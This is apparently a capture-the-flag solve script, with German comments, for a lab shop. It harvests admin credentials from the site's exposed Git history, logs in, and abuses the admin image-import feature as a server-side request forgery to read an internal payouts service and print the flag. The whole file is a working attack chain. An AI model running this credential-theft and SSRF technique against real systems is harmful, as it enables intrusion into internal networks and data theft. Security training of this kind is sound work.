#!/usr/bin/env python3
"""c07: SSRF im Admin-Bildimport. Admin-Login (Credentials aus c03), dann den
internen Dienst abrechnung-intern:9000 über die Import-Funktion abrufen.
Der interne Dienst ist vom Browser nicht erreichbar, nur der Shop kommt dran."""
import re, sys, requests
from _gitwalk import dump_history
BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
# zweites Argument: interner Ziel-Host (Default = echter Docker-Alias)
TARGET = sys.argv[2] if len(sys.argv) > 2 else "http://abrechnung-intern:9000/internal/payouts"

# Admin-Credentials aus dem Git-Verlauf (wie c04)
creds = {}
for _, files in dump_history(BASE):
    for name, content in files:
        if name == "config.py":
            for k in ("ADMIN_USER", "ADMIN_PASSWORD"):
                m = re.search(rf"{k} = '([^']+)'", content)
                if m:
                    creds[k] = m.group(1)

s = requests.Session()
s.headers["Host"] = "admin.kernelstore.de"
s.post(f"{BASE}/login", data={"username": creds["ADMIN_USER"], "password": creds["ADMIN_PASSWORD"]})
r = s.post(f"{BASE}/import", data={"url": TARGET})
print(re.search(r"KS\{[0-9a-f-]{36}\}", r.text).group(0))
